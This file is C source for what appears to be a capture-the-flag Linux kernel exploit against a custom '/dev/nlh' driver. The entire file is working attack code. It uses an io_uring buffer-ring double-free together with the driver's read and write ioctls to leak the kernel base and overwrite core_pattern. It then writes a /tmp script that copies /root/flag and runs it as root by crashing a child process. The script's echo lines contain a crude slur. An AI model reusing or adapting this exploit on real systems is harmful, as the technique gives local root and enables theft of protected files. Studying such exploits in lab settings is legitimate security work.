#define _GNU_SOURCE
#include <fcntl.h>
#include <linux/io_uring.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/syscall.h>
#include <sys/wait.h>

/*
        All kernel protections enabled
	kern ver: 6.19.14
*/

#define VULN_FILE "/dev/nlh"
#define NLH_ADD		_IOW('N', 0x01, uint32_t)
#define NLH_READ	_IOWR('N', 0x02, struct nlh_access)
#define NLH_WRITE	_IOW('N', 0x03, struct nlh_access)

#define NLH_CHUNK_SIZE	56
#define NLH_SLOTS	128

#ifndef IOU_PBUF_RING_DEL
#define IOU_PBUF_RING_MMAP 1
#define IOU_PBUF_RING_INC  2
#define IOU_PBUF_RING_DEL  4
#endif

typedef struct nlh_access {
	uint32_t idx;
	uint32_t resv;
	uint64_t buf;
} req;

int vuln_fd = 0;
uint64_t kbase = 0;

__attribute__((constructor)) void init(void)
{
        setbuf(stdin,  NULL);
        setbuf(stdout, NULL);
        setbuf(stderr, NULL);
}

/* === Helpers === */
long kalloc(unsigned long idx)
{
        req req = {
                .buf = 0,
                .idx = idx,
                .resv = 0
        };
        return ioctl(vuln_fd, NLH_ADD, &req);
}

long kread(unsigned long idx, void *buf)
{
        req req = {
                .buf = (uint64_t)buf,
                .idx = idx,
                .resv = 0
        };
        return ioctl(vuln_fd, NLH_READ, &req);
}

long kwrite(unsigned long idx, void *buf)
{
        req req = {
                .buf = (uint64_t)buf,
                .idx = idx,
                .resv = 0
        };
        return ioctl(vuln_fd, NLH_WRITE, &req);
}

int alloc_ctx(void)
{
        struct io_uring_params params = {0};
        int ring_fd = syscall(SYS_io_uring_setup, 1, &params);
        if (ring_fd < 0) {
                puts("ctx alloc failed");
                exit(EXIT_FAILURE);
        }
        return ring_fd;
}

void alloc_pbuf(int ctx_fd)
{
        struct io_uring_buf_reg reg = {0};
        reg.bgid = 1;
        reg.ring_entries = 16; 
        reg.flags = IOU_PBUF_RING_MMAP;
        int ret = syscall(SYS_io_uring_register, ctx_fd, IORING_REGISTER_PBUF_RING, &reg, 1);
        if (ret < 0) {
                puts("pbuf alloc failed");
                exit(EXIT_FAILURE);
        }
}

void free_pbuf(int ctx_fd)
{
        struct io_uring_buf_reg reg = {0};
        reg.bgid = 1;
        reg.ring_entries = 16; 
        reg.flags = IOU_PBUF_RING_MMAP | IOU_PBUF_RING_DEL;
        syscall(SYS_io_uring_register, ctx_fd, IORING_REGISTER_PBUF_RING, &reg, 1);
        // ^ We don't handle return value here, let's just assume kfree(bl) is reached successfully here :D
}
/* =============== */

void setup_core_pattern_script(void)
{
        system("echo '#!/bin/sh' > /tmp/x");
	system("echo 'echo \"kontol\"' >> /tmp/x");
	system("echo 'echo $1' >> /tmp/x");
	system("echo 'echo \"kontolzz\"' >> /tmp/x");
        system("echo 'cat /root/flag >> /tmp/flag' >> /tmp/x");
        system("chmod +x /tmp/x");
}

int main(void)
{
        vuln_fd = open(VULN_FILE, O_RDWR);
        char *buf = malloc(0x200);

        // -- Setting up 2 io_uring ctx
        int ctx_fd1 = alloc_ctx();
        int ctx_fd2 = alloc_ctx();
        alloc_pbuf(ctx_fd1);
        alloc_pbuf(ctx_fd2);


        // -- First double-free
        free_pbuf(ctx_fd1);
        free_pbuf(ctx_fd1);


        // -- Reclaim and alloc to cpu_entry
        kalloc(0);
        memset(buf, 0x0, 0x200);
        uint64_t cpu_entry = 0xfffffe0000000040;
        *((uint64_t*)buf + 4) = cpu_entry;
        kwrite(0, buf);
        
        kalloc(1);
        kalloc(2);
        memset(buf, 0x0, 0x200);
        kread(2, buf);
        // hexdump(buf, 0x200);

        kbase = *(uint64_t*)(buf+4) - 0xee00;
        printf("[+] kbase: %p\n", (void*)kbase);
        uint64_t core_pattern = kbase + 0x1d7eb00;
        printf("[+] core_pattern : %p\n", (void*)core_pattern);


        // -- Second double-free
        free_pbuf(ctx_fd2);
        free_pbuf(ctx_fd2);


        // -- Overwrite core_pattern
        kalloc(3);
        memset(buf, 0x0, 0x200);
        *((uint64_t*)buf + 4) = core_pattern;
        kwrite(3, buf);
        
        kalloc(4);
        kalloc(5);
        memset(buf, 0x0, 0x200);
        strcpy(buf, "|/tmp/x");
        kwrite(5, buf);
        // hexdump(buf, 0x200);


        setup_core_pattern_script();


        // -- Trigger core_pattern
        pid_t pid = fork();
        if (pid < 0) {
                perror("[-] fork failed");
                return 1;
        }

        if (pid == 0) {
                // ============================================================
                // CHILD PROCESS: Responsible for triggering the core dump trap
                // ============================================================
                printf("[*] Child process running. Preparing to trigger core_pattern via crash...\n");
                
                volatile int *crash_trigger = NULL;
                *crash_trigger = 0x42; 

                _exit(0); // <-- shouldn't reach this part, kernel already panicked
        } else {
                // ============================================================
                // PARENT PROCESS: Maintains the vulnerable heap slots intact
                // ============================================================
                
                // Wait for child process to trigger execution of core_pattern script
                wait(NULL);
                
                printf("[+] /root/flag extracted to /tmp/flag: ");
                system("cat /tmp/flag");

                // Kernel will panic upon program termination. This is unnecessary, just for cleanliness
                while (1) {
                        sleep(1);
                }
        }
        return 0;
}

/*
0xffffffffc00001af kmalloc
0xffffffff8178a756 io_register_pbuf_ring+358 kmalloc
0xffffffff8178a87c io_register_pbuf_ring+652 kfree
*/
